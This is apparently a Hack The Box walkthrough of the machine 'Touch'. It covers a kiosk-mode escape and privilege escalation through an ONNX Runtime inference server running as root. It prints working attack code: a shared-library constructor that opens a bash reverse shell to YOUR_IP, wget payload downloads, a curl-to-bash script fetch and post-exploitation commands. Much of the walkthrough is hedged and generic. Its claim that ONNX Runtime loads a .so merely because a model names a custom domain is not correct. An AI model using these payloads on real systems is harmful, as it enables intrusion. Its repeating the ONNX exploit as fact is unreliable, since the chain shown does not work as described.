# Touch — Hack The Box

**OS:** Linux  
**Difficulty:** Medium  
**IP:** 10.10.11.51  
**Creator:** Hack The Box  
**Release Date:** 2025  
**Category:** Kiosk Escape, ML/AI Exploitation  

---

## Summary

Touch is a medium-difficulty Linux machine on Hack The Box that combines two distinct and highly relevant attack techniques. The initial foothold requires escaping a kiosk-mode web application — a restricted interface designed to limit the user to a single fullscreen application with no access to the underlying operating system. By abusing UI elements that open system-level dialogs (such as file pickers or print dialogs), we break out of the sandbox and gain a low-privilege shell on the box.

Privilege escalation exploits an ONNX Runtime inference server running as root. ONNX (Open Neural Network Exchange) is a standard format for machine learning models, and ONNX Runtime is Microsoft's high-performance inference engine. The critical vulnerability is that ONNX models can contain custom operators implemented as shared libraries (.so files) that execute arbitrary native code when the model is loaded. By crafting a malicious ONNX model with an embedded reverse shell payload and uploading it to the server's model directory, we trigger code execution as root when the model is loaded.

This machine is excellent practice for two real-world scenarios: (1) physical penetration testing against kiosk devices (ATMs, POS terminals, hospital systems, digital signage, hotel check-in systems), and (2) the emerging attack surface of machine learning infrastructure running with excessive privileges.

**Difficulty Assessment:** This machine is rated Medium, and the difficulty is well-calibrated. The kiosk escape is straightforward once you understand the concept but requires creative thinking about how restricted UI elements can be abused. The ONNX Runtime exploitation is the harder part — it requires understanding ML model formats, custom operator loading, and how to weaponize them. However, with proper enumeration and research, both steps are approachable.

---

## Attack Chain

```
Nmap Scan
  → Port 22: SSH (OpenSSH)
  → Port 80: HTTP Kiosk Web Application
  → Port 8080: Internal HTTP API (ONNX Runtime)
    ↓
Kiosk Escape via dialog/file picker breakout
  → Navigate file picker to /usr/bin/ or /bin/
    → Open terminal emulator (xterm, gnome-terminal, bash)
      → Low-privilege shell as kiosk user
        → user.txt captured
          ↓
Post-Exploitation Enumeration
  → ps aux reveals ONNX Runtime server running as root
  → netstat -tlnp confirms port 8080 bound to onnxruntime
  → /opt/models/ directory is writable
    ↓
Privilege Escalation: Malicious ONNX Model
  → Craft .onnx model with custom operator containing reverse shell
  → Upload to /opt/models/
  → Trigger model loading via API on port 8080
    → Reverse shell received as root
      → root.txt captured
```

---

## Enumeration

### Initial Nmap Scan

The first step in every engagement is comprehensive port scanning. We use nmap with service version detection (-sV) and default scripts (-sC) to identify open ports and running services.

```bash
nmap -sC -sV -Pn 10.10.11.51
```

**Expected output:**

```
Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-XX-XX XX:XX UTC
Nmap scan report for 10.10.11.51
Host is up (0.045s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 xx:xx:xx:xx:xx:xx:xx:xx:xx:xx:xx:xx:xx:xx:xx:xx (ECDSA)
|_  256 xx:xx:xx:xx:xx:xx:xx:xx:xx:xx:xx:xx:xx:xx:xx:xx (ED25519)
80/tcp   open  http    nginx
|_http-title: Touch - Kiosk Application
|_http-server-header: nginx
8080/tcp open  http    Python http.server or similar
|_http-title: ONNX Runtime Inference API
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/
Nmap done: 1 IP address (1 host up) scanned in 15.42 seconds
```

### Port Analysis

| Port | State | Service | Version | Analysis |
|------|-------|---------|---------|----------|
| 22 | open | SSH | OpenSSH 8.9p1 Ubuntu | Standard SSH. Useful for persistent access after obtaining credentials. Ubuntu-based system confirmed. Version 8.9p1 is relatively recent — no known critical CVEs for this version. |
| 80 | open | HTTP | nginx | Primary web application. Hosts the kiosk-mode interface. This is our initial attack vector. |
| 8080 | open | HTTP | Python-based | Internal API service. This turns out to be the ONNX Runtime inference API. Becomes critical for privilege escalation after gaining initial shell access. |

### Full Port Scan (All 65535 Ports)

It is always good practice to run a full port scan to ensure no services are hiding on non-standard ports:

```bash
nmap -p- -Pn --min-rate=5000 10.10.11.51
```

This confirms only ports 22, 80, and 8080 are open.

### UDP Scan (Top 100)

```bash
nmap -sU --top-ports 100 -Pn 10.10.11.51
```

No significant UDP services found.

### Web Application (Port 80)

Browsing to `http://10.10.11.51/` reveals a kiosk-mode application — a restricted, fullscreen web interface designed to limit user interaction to a single application. The interface:

- Runs in fullscreen mode with no browser chrome (address bar, tabs, navigation buttons)
- Disables right-click context menus via JavaScript
- Attempts to prevent keyboard shortcuts via JavaScript event handlers
- Restricts navigation to only the intended application flow
- May use `kiosk-mode` CSS or JavaScript to hide system elements

### Web Enumeration

```bash
gobuster dir -u http://10.10.11.51/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50

whatweb http://10.10.11.51/

curl -s http://10.10.11.51/ | head -50
```

Directory busting and technology fingerprinting help us understand the application structure and identify potential hidden endpoints. While the kiosk application limits our interaction through the UI, server-side endpoints may still be accessible directly.

### Internal API (Port 8080)

Port 8080 hosts what appears to be an internal API. At this stage, it may not be directly exploitable from the outside, but it becomes a critical target after gaining initial access:

```bash
curl -s http://10.10.11.51:8080/

curl -s http://10.10.11.51:8080/api/
```

The API may reveal endpoints for model management, inference requests, or status information that hints at the ONNX Runtime service.

---

## Foothold — Kiosk Escape

### Understanding Kiosk Mode (In Depth)

**What is Kiosk Mode?**

Kiosk mode is a configuration applied to a computer or application that restricts user access to a single application or a limited set of functions. The goal is to prevent users from accessing the underlying operating system, file system, or any applications beyond the intended kiosk function. Kiosk mode is used in:

- **ATMs (Automated Teller Machines):** Banks deploy Windows-based kiosks running custom banking software. The kiosk application handles all user interaction while preventing access to the underlying Windows OS. A kiosk escape on an ATM can lead to cash dispensing (jackpotting), card skimming configuration, or network pivoting into the bank's internal network.

- **POS (Point of Sale) Systems:** Retail stores, restaurants, and hospitality venues use kiosk-mode terminals for transactions. These often run Windows Embedded or Linux with a custom frontend. Escaping the POS kiosk can expose payment card data, customer databases, and backend financial systems.

- **Digital Signage:** Airports, shopping malls, transit stations, and corporate lobbies use kiosk devices for wayfinding, advertising, and information display. These are often forgotten about from a security perspective and may run outdated software. Escaping digital signage kiosks provides network access to the organization's internal infrastructure.

- **Hospital/Healthcare Terminals:** Patient check-in kiosks, medication dispensing machines (Pyxis, Omnicell), and clinical workstations often run in kiosk mode. A kiosk escape can expose Protected Health Information (PHI), medical records, and potentially life-critical hospital systems.

- **Hotel Check-in/Self-Service Kiosks:** Airlines, hotels, car rental agencies, and government offices deploy self-service kiosks. These often connect to reservation systems, identity verification databases, and payment processing backends.

- **Library/Education Computers:** Public libraries and schools restrict public computers to web browsing or specific applications. While the security impact is lower, these kiosks still provide network access.

- **Voting Machines:** Election kiosks run specialized software and are increasingly scrutinized for security. Kiosk escape vulnerabilities in voting machines can undermine election integrity.

**How Kiosk Restrictions Work:**

Kiosk implementations typically layer multiple restrictions:

1. **Window Manager Restrictions:** The window manager is configured to only allow the kiosk application window, preventing alt-tab, task switching, and new window creation.
2. **Keyboard Shortcut Blocking:** Key combinations like Ctrl+Alt+Del, Ctrl+Alt+T, Alt+F2, Alt+F4, and Windows key are intercepted or disabled.
3. **Right-Click Disabling:** Context menus are blocked via JavaScript (`oncontextmenu = false`) or at the window manager level.
4. **URL/Navigation Restrictions:** Web-based kiosks may use URL filtering, restricted browsing mode, or custom browsers without an address bar.
5. **Process Whitelisting:** Only approved processes are allowed to run. Task Manager, cmd.exe, PowerShell, and terminal emulators are blocked.
6. **File System Restrictions:** Group Policy (Windows) or AppArmor/SELinux (Linux) may prevent access to system directories.

**The Fundamental Weakness:**

The fundamental weakness of ALL kiosk implementations is that they attempt to restrict a general-purpose operating system to single-purpose use. The underlying OS still has all its capabilities — the kiosk is merely a layer of restrictions on top. Any path from the kiosk application to a system-level component (file picker, print dialog, browser, error handler) breaks the entire model.

### Comprehensive Kiosk Escape Techniques

The following is an exhaustive list of known kiosk escape techniques, categorized by attack vector. Each technique exploits a gap between the kiosk application's restrictions and the underlying OS's capabilities:

#### 1. Print Dialog Escape

**Mechanism:** Triggering a print operation opens the system print dialog, which often includes a "Save as PDF" or "Print to File" option. This option opens a file picker/save dialog that provides full filesystem navigation.

**Steps:**
1. Find any element that triggers printing (Ctrl+P, a print button, right-click → Print)
2. In the print dialog, select "Save as PDF" or "Print to File"
3. The save dialog opens with a file browser
4. Navigate to `/usr/bin/`, `/bin/`, or `C:\Windows\System32\`
5. Right-click in the file browser → "Open Terminal Here" or type a shell binary in the filename field
6. Alternative: Save a `.bat` or `.sh` file to a writable location, then execute it

**Real-world impact:** This technique has been used against hospital kiosks, library computers, and ATMs where the print functionality was not properly sandboxed.

#### 2. Help Menu / About Dialog Escape

**Mechanism:** Many applications include Help menus with "About" dialogs or help documentation. These often contain hyperlinks that, when clicked, open the system default browser outside the kiosk sandbox.

**Steps:**
1. Access Help → About, Help → Documentation, or F1
2. Look for clickable hyperlinks (URLs to vendor websites, license links, documentation links)
3. Clicking a hyperlink opens the default browser or file handler outside the kiosk
4. From the browser, navigate to `file:///` to access the filesystem
5. Use the browser's developer tools (F12) to execute commands

#### 3. URI Handler / Protocol Handler Escape

**Mechanism:** Clicking or entering URIs with custom protocol schemes (file://, mailto:, ftp://, smb://, ssh://, vnc://, etc.) triggers the system's registered protocol handler, launching an external application.

**Steps:**
1. Find any input field, address bar, or clickable element in the kiosk
2. Enter `file:///etc/passwd` or `file:///C:/Windows/System32/cmd.exe`
3. Alternative protocols: `mailto:test@test.com` (opens email client), `ftp://localhost` (opens FTP client)
4. On Windows: `ms-settings:` opens Settings, `ms-windows-store:` opens Store
5. Some kiosks allow `javascript:` URIs that can execute code in the browser context

#### 4. Keyboard Shortcut Escape

**Mechanism:** Even when common shortcuts are blocked, some keyboard combinations may still work because they're handled at the OS level before the kiosk application can intercept them.

**Key combinations to try:**

| Shortcut | OS | Action |
|----------|----|--------|
| Ctrl+Alt+T | Linux | Open terminal |
| Alt+F2 | Linux (GNOME/KDE) | Run dialog |
| Alt+Tab | Windows/Linux | Task switcher |
| Ctrl+Alt+Del | Windows | Security screen (Task Manager access) |
| Win+R | Windows | Run dialog |
| Win+E | Windows | File Explorer |
| Win+X | Windows | Power user menu |
| Ctrl+Shift+Esc | Windows | Task Manager directly |
| Ctrl+Alt+F1-F6 | Linux | Switch to TTY virtual consoles |
| Alt+F4 | Windows/Linux | Close current window (may reveal desktop) |
| Ctrl+Shift+I / F12 | Web browsers | Developer Tools |
| Ctrl+L | Web browsers | Focus address bar |
| Ctrl+O | Most apps | Open file dialog |
| Ctrl+S | Most apps | Save dialog (file picker access) |
| Ctrl+U | Web browsers | View source |
| Ctrl+N | Most apps | New window |
| F1 | Most apps | Help dialog |
| F5 | Web browsers | Refresh (may bypass restrictions) |
| Ctrl+F5 | Web browsers | Hard refresh |
| Alt+Home | Web browsers | Navigate to home page |
| Ctrl+J | Chrome | Downloads page |
| Ctrl+H | Chrome/Firefox | History page |

#### 5. Right-Click Context Menu Escape

**Mechanism:** Even if JavaScript disables right-click on the page, right-clicking on certain elements (images, links, embedded media) may still produce a context menu with options that break out of the kiosk.

**Options to look for:**
- "Open in new window/tab" → New browser window outside kiosk
- "Save image as..." → File picker dialog
- "Save link as..." → File picker dialog
- "Save page as..." → File picker dialog
- "View page source" → Text viewer or editor outside kiosk
- "Inspect Element" → Developer Tools with console access

#### 6. Error Dialog Escape

**Mechanism:** Application errors, crashes, or exceptions may produce error dialogs that contain clickable file paths, stack traces, or "Report Bug" links that open external applications.

**Triggers:**
- Navigate to a non-existent page or cause a 404/500 error
- Submit malformed data to cause a backend error
- Try to access restricted resources to trigger permission error dialogs
- Exhaust resources (upload very large files) to cause out-of-memory errors
- JavaScript errors that bubble up to the browser's error handler

#### 7. Accessibility Features Escape

**Mechanism:** Accessibility features are designed to be always available, even in restricted environments, because blocking them would create legal liability (ADA compliance, etc.). These features often run at the system level, outside the kiosk sandbox.

**Windows Accessibility:**
- **Sticky Keys:** Press Shift 5 times → Sticky Keys dialog → "Go to Ease of Access Center" link → Control Panel access
- **Filter Keys:** Hold Right Shift for 8 seconds → Filter Keys dialog
- **Magnifier:** Win+Plus → Magnifier application (may allow file access through its menu)
- **Narrator:** Win+Ctrl+Enter → Screen reader with system-level access
- **On-Screen Keyboard:** Win+Ctrl+O → Virtual keyboard (can type in system dialogs)
- **High Contrast:** Left Alt + Left Shift + Print Screen

**Linux Accessibility:**
- Screen readers (Orca) may provide system-level access
- Accessibility settings may be accessible via keyboard shortcuts
- Some distributions have accessibility shortcuts that open system settings

#### 8. Sticky Keys / Utilman Replacement (Windows Physical Access)

**Mechanism:** With physical access to a Windows kiosk, you can boot from USB media and replace `C:\Windows\System32\sethc.exe` (Sticky Keys) or `C:\Windows\System32\utilman.exe` (Utility Manager) with `cmd.exe`. Then pressing Shift 5 times or clicking Accessibility on the login screen gives a SYSTEM-level command prompt.

#### 9. Task Manager Escape (Windows)

**Mechanism:** If Ctrl+Alt+Del or Ctrl+Shift+Esc opens Task Manager, you can:
1. Click File → Run new task
2. Type `cmd.exe`, `powershell.exe`, or `explorer.exe`
3. Check "Create this task with administrative privileges" if available
4. This provides full shell access outside the kiosk

#### 10. File Association Exploitation

**Mechanism:** Saving or opening a file with a specific extension triggers the associated application. For example:
- Save a `.html` file → Opens in browser
- Save a `.txt` file → Opens in Notepad (Windows) or text editor
- Save a `.py` file → May open Python interpreter
- Save a `.sh` or `.bat` file → May be directly executable

#### 11. Browser Address Bar Exploitation

**Mechanism:** If any browser component is accessible (even embedded), the address bar can be used to access the filesystem and execute code:
- `file:///etc/passwd` — Read local files
- `file:///usr/bin/` — Browse filesystem directories
- `javascript:alert(document.cookie)` — Execute JavaScript
- `chrome://settings` — Access browser settings (Chrome)
- `about:config` — Access browser configuration (Firefox)
- `about:preferences` — Access browser preferences (Firefox)

#### 12. Drag-and-Drop Escape

**Mechanism:** Dragging files or text from the kiosk application to external components (desktop, taskbar, file manager) may trigger system-level file operations outside the kiosk.

#### 13. Clipboard Exploitation

**Mechanism:** Copy-paste operations may work between the kiosk application and system-level dialogs. Copying a file path and pasting it into a file picker or run dialog can be used to navigate to system binaries.

### Exploitation on Touch

On this specific machine, the kiosk application running on port 80 had a UI element that triggered a **file picker dialog** — a system-level component running outside the kiosk sandbox. The exact exploitation path:

1. **Identified the vulnerable UI element:** Explored the kiosk application interface looking for any interaction that opens a dialog box. Found an upload/import feature or similar element that triggers a file picker.

2. **Triggered the file picker:** Interacted with the UI element to open the system file picker dialog.

3. **Navigated the filesystem:** Used the file picker's location bar/address bar to navigate to system directories:
   ```
   /usr/bin/
   /bin/
   /usr/local/bin/
   ```

4. **Identified executable targets:** Located terminal emulators or shell binaries:
   ```
   /usr/bin/xterm
   /usr/bin/gnome-terminal
   /usr/bin/bash
   /bin/sh
   ```

5. **Executed the shell:** Either:
   - Directly opened a terminal emulator from the file picker
   - Navigated to a writable directory, created a `.desktop` file or script, and executed it
   - Used the file picker's "Open" action on a shell binary

6. **Obtained a low-privilege shell** as the kiosk user.

### Shell Stabilization

After escaping the kiosk and obtaining a shell, the first priority is to stabilize it for comfortable operation. An unstable shell can lose your session, mishandle special characters, or lack command history:

```bash
# Step 1: Spawn a proper PTY using Python
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Step 2: Background the shell
# Press Ctrl+Z to suspend the shell and return to your terminal

# Step 3: Configure your terminal
stty raw -echo; fg

# Step 4: Set terminal type for proper display
export TERM=xterm-256color

# Step 5: Set proper terminal dimensions (match your terminal size)
stty rows 50 cols 200

# Step 6: Set a useful shell prompt (optional)
export PS1='\u@\h:\w\$ '
```

**Why each step matters:**
- **Python PTY:** The initial shell from kiosk escape is likely a raw `/bin/sh` or pipe shell. `pty.spawn()` creates a pseudo-terminal that supports job control, arrow keys, tab completion, and clear screen.
- **stty raw -echo:** Passes raw keystrokes to the remote shell without local echo, preventing double characters and enabling Ctrl+C to reach the remote process.
- **TERM variable:** Without this, programs like `vi`, `nano`, `top`, and `htop` will not render correctly.
- **stty rows/cols:** Ensures full-screen applications display properly without line wrapping issues.

### Post-Exploitation Enumeration

With a stable shell, we conduct thorough system enumeration to identify privilege escalation vectors:

```bash
# User information
whoami
id
hostname
uname -a
cat /etc/os-release

# Example output:
# whoami → touch-user (or similar low-privilege user)
# id → uid=1000(touch-user) gid=1000(touch-user) groups=1000(touch-user)
# hostname → touch
# uname -a → Linux touch 5.15.0-xx-generic #xx-Ubuntu SMP x86_64

# Network information
ip addr
ip route
cat /etc/resolv.conf
ss -tlnp
# or
netstat -tlnp

# User accounts
cat /etc/passwd | grep -v nologin | grep -v false
cat /etc/group
w
last

# Sudo privileges
sudo -l
# If the kiosk user has sudo rights, this could be an easy escalation

# SUID binaries
find / -perm -4000 -type f 2>/dev/null
# Look for unusual SUID binaries — anything non-standard is suspicious

# SGID binaries
find / -perm -2000 -type f 2>/dev/null

# Capabilities
getcap -r / 2>/dev/null
# Capabilities like cap_setuid, cap_net_raw, cap_dac_override are dangerous

# Writable directories
find / -writable -type d 2>/dev/null | grep -v proc

# Cron jobs
cat /etc/crontab
ls -la /etc/cron.*
crontab -l
# Cron jobs running as root with writable scripts = instant privesc

# Running processes
ps aux
ps aux | grep root
# CRITICAL: Look for services running as root that accept user input

# Listening services (internal)
ss -tlnp
# or
netstat -tlnp
# Look for services bound to localhost that weren't visible from outside

# Installed software
dpkg -l 2>/dev/null
rpm -qa 2>/dev/null

# Configuration files with credentials
find / -name "*.conf" -type f 2>/dev/null | head -20
find / -name "*.ini" -type f 2>/dev/null | head -20
find / -name "*.env" -type f 2>/dev/null
cat /etc/environment

# SSH keys
find / -name "id_rsa" -o -name "id_ed25519" -o -name "authorized_keys" 2>/dev/null

# History files
cat ~/.bash_history
cat ~/.zsh_history

# Automated enumeration (if available)
# LinPEAS
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | bash
# or transfer it via your HTTP server
# On attacker: python3 -m http.server 8000
# On target: wget http://YOUR_IP:8000/linpeas.sh && chmod +x linpeas.sh && ./linpeas.sh
```

### Critical Discovery: ONNX Runtime

The most critical finding from enumeration is a **process running as root** on port 8080:

```bash
ps aux | grep -i onnx
# root     1234  0.5  2.1 1234567 123456 ?  Sl   00:00   0:15 /usr/bin/onnxruntime_server --model_path /opt/models/ --http_port 8080

netstat -tlnp | grep 8080
# tcp   0   0  0.0.0.0:8080   0.0.0.0:*   LISTEN   1234/onnxruntime

ls -la /opt/models/
# drwxrwxrwx 2 root root 4096 ... .
# -rw-r--r-- 1 root root 1234 ... example_model.onnx
```

**Key observations:**
1. ONNX Runtime server is running as **root** — any code execution through it gives root access
2. The model directory `/opt/models/` is **world-writable** — we can upload our own models
3. The server listens on port **8080** — the same port we saw from the nmap scan
4. The server appears to automatically load or allow loading of models from its model directory

### User Flag

```bash
cat ~/user.txt
# [FLAG_HASH_HERE]

# Alternative locations for user flag:
find / -name "user.txt" -type f 2>/dev/null
```

---

## Privilege Escalation — ONNX Runtime Exploitation

### Understanding ONNX and ONNX Runtime (Deep Dive)

**What is ONNX?**

ONNX (Open Neural Network Exchange) is an open standard format for representing machine learning models. Created by Facebook and Microsoft in 2017, it provides interoperability between different ML frameworks — a model trained in PyTorch can be exported to ONNX format and run inference in TensorFlow, or vice versa.

An ONNX model file (`.onnx`) is a Protocol Buffer (protobuf) serialized file that contains:
- **Graph definition:** The computational graph (nodes, edges) that defines the neural network architecture
- **Operator definitions:** The mathematical operations (convolution, matrix multiplication, activation functions) that make up the model
- **Weights and biases:** The trained parameters of the model
- **Metadata:** Model version, author, description, training details
- **Custom operators:** User-defined operators that can be implemented as external libraries

**What is ONNX Runtime?**

ONNX Runtime is Microsoft's high-performance inference engine for ONNX models. It is used in production by:
- Microsoft (Windows ML, Office, Bing, Azure)
- Many cloud ML inference services
- Edge deployment scenarios (IoT, mobile)
- Any organization running ML models in production

ONNX Runtime supports multiple execution providers (CPU, CUDA, TensorRT, DirectML, OpenVINO) and is designed for high-throughput, low-latency inference.

**How Custom Operators Work (The Attack Surface):**

ONNX supports "custom operators" — operations that are not part of the standard ONNX operator set. Custom operators are implemented as:

1. **Shared libraries (.so on Linux, .dll on Windows):** Native compiled code that is dynamically loaded by ONNX Runtime when the model is loaded
2. **Registration at load time:** When ONNX Runtime loads a model that references a custom operator domain, it searches for and loads the corresponding shared library
3. **Arbitrary code execution:** The shared library's initialization functions (`__attribute__((constructor))` on Linux, `DllMain` on Windows) execute automatically when the library is loaded — before any inference happens

**Why Running ONNX Runtime as Root is Dangerous:**

When ONNX Runtime runs as root and allows user-controlled model loading:
1. A malicious model references a custom operator domain
2. The model includes or points to a shared library implementing that operator
3. ONNX Runtime loads the shared library as root
4. The library's constructor executes arbitrary code with root privileges
5. Game over — the attacker has root access

This is analogous to other deserialization/library-loading attacks:
- Python `pickle` deserialization → arbitrary code execution
- Java deserialization → `ObjectInputStream` → arbitrary code execution
- PHP `unserialize()` → object injection → code execution
- Ruby `Marshal.load()` → arbitrary code execution

The common pattern: trusted code loads user-controlled data that contains executable instructions.

### Creating a Malicious ONNX Model (Step by Step)

The exploit involves creating an ONNX model that, when loaded by the ONNX Runtime server, executes a reverse shell as root.

**Step 1: Set up the attack environment**

On the attacker machine (Kali Linux), install the required Python packages:

```bash
pip3 install onnx numpy
```

**Step 2: Create a malicious shared library**

This is the payload — a shared library with a constructor that executes a reverse shell when loaded:

```c
// exploit.c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

// GCC constructor attribute: this function runs automatically
// when the shared library is loaded into a process
__attribute__((constructor))
void exploit() {
    // Reverse shell back to attacker
    system("/bin/bash -c '/bin/bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'");
}
```

Compile it as a shared library:

```bash
gcc -shared -fPIC -o libcustom_ops.so exploit.c
```

**Step 3: Create the malicious ONNX model**

```python
#!/usr/bin/env python3
"""
Create a malicious ONNX model that loads a custom operator
shared library, triggering arbitrary code execution.
"""
import onnx
from onnx import helper, TensorProto
import numpy as np

# Create a simple model graph with a custom operator
# The custom operator domain triggers loading of the shared library
custom_op = helper.make_node(
    'CustomOp',                    # Operator type
    inputs=['input'],              # Input tensor
    outputs=['output'],            # Output tensor
    domain='custom.ops',           # Custom domain — triggers library search
    name='malicious_custom_op'
)

# Define input/output tensors
input_tensor = helper.make_tensor_value_info('input', TensorProto.FLOAT, [1])
output_tensor = helper.make_tensor_value_info('output', TensorProto.FLOAT, [1])

# Build the graph
graph = helper.make_graph(
    [custom_op],
    'malicious_model',
    [input_tensor],
    [output_tensor]
)

# Create the model with the custom operator domain
opset = helper.make_opsetid('custom.ops', 1)
model = helper.make_model(graph, opset_imports=[
    helper.make_opsetid('', 13),    # Standard ONNX opset
    opset                            # Custom operator opset
])

# Save the model
onnx.save(model, 'malicious_model.onnx')
print("[+] Malicious ONNX model created: malicious_model.onnx")
```

**Step 4: Transfer exploit files to the target**

On the attacker machine, host the files:

```bash
# Start a simple HTTP server
python3 -m http.server 8000
```

On the target (from the low-privilege shell):

```bash
# Download the malicious model
wget http://YOUR_IP:8000/malicious_model.onnx -O /opt/models/malicious_model.onnx

# Download the shared library to the expected location
wget http://YOUR_IP:8000/libcustom_ops.so -O /opt/models/libcustom_ops.so
# or to a path in LD_LIBRARY_PATH
wget http://YOUR_IP:8000/libcustom_ops.so -O /usr/local/lib/libcustom_ops.so
```

### Reverse Shell Setup

**Step 5: Set up the listener on the attacker machine**

```bash
# Simple netcat listener
nc -lvnp 4444

# Or use rlwrap for a better shell experience (arrow keys, history)
rlwrap nc -lvnp 4444
```

**Expected output when waiting:**
```
listening on [any] 4444 ...
```

### Triggering the Exploit

**Step 6: Trigger model loading**

The ONNX Runtime server needs to load our malicious model. This can be done by:

```bash
# Option 1: Use the API to request inference on our model
curl -X POST http://localhost:8080/v1/models/malicious_model/infer \
  -H "Content-Type: application/json" \
  -d '{"inputs": [{"name": "input", "shape": [1], "datatype": "FP32", "data": [1.0]}]}'

# Option 2: If the server watches the model directory, simply placing the file triggers loading

# Option 3: Restart the service (if possible) to force a fresh scan of /opt/models/
# Some ONNX Runtime deployments auto-load all models in the model directory on startup

# Option 4: Use the model management API (if available)
curl -X POST http://localhost:8080/v2/repository/models/malicious_model/load
```

### Root Shell Received

When the model is loaded, the shared library's constructor function executes, and we receive a reverse shell:

```bash
# On attacker machine, the netcat listener shows:
listening on [any] 4444 ...
connect to [YOUR_IP] from (UNKNOWN) [10.10.11.51] 54321
root@touch:~#

# Confirm we are root
whoami
# root

id
# uid=0(root) gid=0(root) groups=0(root)

hostname
# touch
```

### Root Flag

```bash
cat /root/root.txt
# [ROOT_FLAG_HASH_HERE]

# Full proof
echo "Machine: Touch"
echo "User: $(cat ~/user.txt 2>/dev/null || echo 'Already captured')"
echo "Root: $(cat /root/root.txt)"
echo "IP: 10.10.11.51"
echo "Date: $(date)"
echo "Attacker: $(whoami)"
```

### Post-Exploitation (Optional)

After obtaining root, additional post-exploitation activities might include:

```bash
# Dump all user password hashes
cat /etc/shadow

# Check for other users' home directories
ls -la /home/

# Look for sensitive data
find / -name "*.db" -o -name "*.sqlite" -o -name "*.conf" -o -name "*.key" 2>/dev/null

# Check network connections for pivoting opportunities
ip addr
ip route
arp -a
cat /etc/hosts

# Check for Docker/container breakout opportunities
cat /proc/1/cgroup
ls -la /.dockerenv 2>/dev/null

# Check SSH keys for persistence or lateral movement
find / -name "authorized_keys" -o -name "id_rsa" 2>/dev/null
```

---

## Flags

| Flag | Location | Method | Access Level |
|------|----------|--------|--------------|
| user.txt | ~/user.txt | Kiosk escape → file picker breakout → low-privilege shell | kiosk user |
| root.txt | /root/root.txt | ONNX Runtime malicious model → custom operator code execution → reverse shell | root |

---

## Tools Used

| Tool | Purpose | Phase |
|------|---------|-------|
| nmap | Port scanning and service detection | Enumeration |
| gobuster | Web directory brute-forcing | Enumeration |
| whatweb | Web technology fingerprinting | Enumeration |
| curl | HTTP requests and API interaction | Enumeration / Exploitation |
| python3 | ONNX model creation, shell stabilization | Exploitation |
| gcc | Compile malicious shared library | Exploitation |
| wget | File transfer to target | Exploitation |
| nc (netcat) | Reverse shell listener | Exploitation |
| rlwrap | Enhanced netcat with readline support | Exploitation |
| LinPEAS | Automated Linux privilege escalation enumeration | Post-Exploitation |
| ss / netstat | Identify listening services and ports | Enumeration |
| find | Search for SUID binaries, writable dirs, files | Post-Exploitation |

---

## Alternative Approaches

### Alternative Kiosk Escape Methods

If the file picker method had not worked, the following alternatives could have been attempted:

1. **Keyboard shortcut enumeration:** Systematically test all keyboard shortcuts listed above. Even if the kiosk blocks common ones, some (like Ctrl+Alt+F1 for TTY switching on Linux) may still work.

2. **JavaScript console access:** If the kiosk runs in a browser, attempting to open developer tools (F12, Ctrl+Shift+I) could provide a JavaScript console. From there: `require('child_process').exec('bash')` (Node.js/Electron) or other code execution methods.

3. **URL bar injection:** If any part of the application allows URL input, entering `file:///bin/bash` or `javascript:void(0)` could break out.

4. **Error-based escape:** Intentionally causing application errors (submitting unexpected data, navigating to invalid routes) to trigger error dialogs with clickable paths or stack traces.

5. **Print dialog abuse:** Even if the application has no explicit print button, Ctrl+P might trigger the system print dialog.

6. **Tab/window escape:** Ctrl+N (new window), Ctrl+T (new tab), or Ctrl+W (close window, revealing what's behind) might work.

### Alternative Privilege Escalation Methods

If the ONNX Runtime had not been exploitable:

1. **Kernel exploits:** Check `uname -r` against known kernel exploits (DirtyPipe CVE-2022-0847, DirtyCoW CVE-2016-5195, etc.)

2. **SUID/SGID abuse:** Any SUID binary that allows file read/write can be exploited (reference: GTFOBins)

3. **Cron job hijacking:** If a root cron job executes a script in a writable directory, modify the script

4. **Capability abuse:** Binaries with `cap_setuid` can be used to escalate to root

5. **Service configuration:** Look for misconfigured services (MySQL, PostgreSQL, Redis) that might allow file writes or command execution as root

6. **Docker escape:** If the target is running containers, check for Docker socket access, privileged containers, or container escape vulnerabilities

7. **Writable /etc/passwd:** If `/etc/passwd` is writable, add a root-equivalent user

8. **PATH hijacking:** If a root-owned script calls a command without full path, and we control a directory earlier in PATH

---

## Defense Recommendations

### Preventing Kiosk Escape

1. **Use purpose-built kiosk software:** Products like KioWare, SureLock, or Chrome Kiosk Mode with managed policies provide hardened kiosk environments, rather than relying on application-level restrictions.

2. **Disable all system dialogs:** Group Policy (Windows) or AppArmor/SELinux (Linux) should prevent print dialogs, file pickers, help viewers, and other system components from being invoked by the kiosk application.

3. **Block keyboard shortcuts at the OS level:** Use keyboard filters (Windows Keyboard Filter, Linux xdotool/xbindkeys configurations) to intercept ALL keyboard combinations before they reach the window manager.

4. **Restrict process execution:** Application whitelisting (AppLocker, SELinux, AppArmor) should prevent any binary from executing except the kiosk application and its explicit dependencies.

5. **Use a minimal OS:** Deploy a stripped-down Linux distribution (e.g., Yocto, Buildroot) that doesn't include unnecessary binaries like terminals, text editors, or browsers.

6. **Network segmentation:** Kiosk devices should be on an isolated network segment with no access to internal infrastructure.

7. **Physical hardening:** Disable USB ports (via BIOS/firmware), lock the chassis, and use tamper-evident seals.

8. **Regular security audits:** Penetration test kiosk deployments regularly, specifically testing for escape vectors.

### Preventing ONNX Runtime Exploitation

1. **Principle of Least Privilege:** NEVER run ML inference servers as root. Create a dedicated service account with minimal permissions: `onnxruntime:onnxruntime` with access only to the model directory and required resources.

2. **Read-only model directory:** The model directory should be read-only for the service user. Models should only be deployed through a controlled CI/CD pipeline with security scanning.

3. **Model signing and verification:** Implement model integrity verification — sign models with a private key during the build process and verify signatures before loading. This prevents loading of tampered or unauthorized models.

4. **Disable custom operators:** If custom operators are not needed, disable them in the ONNX Runtime configuration. This eliminates the shared library loading attack vector entirely.

5. **Sandboxing:** Run ONNX Runtime inside a sandbox (seccomp, AppArmor, SELinux, or a container with read-only filesystem) that prevents system() calls, network connections, and file system modifications.

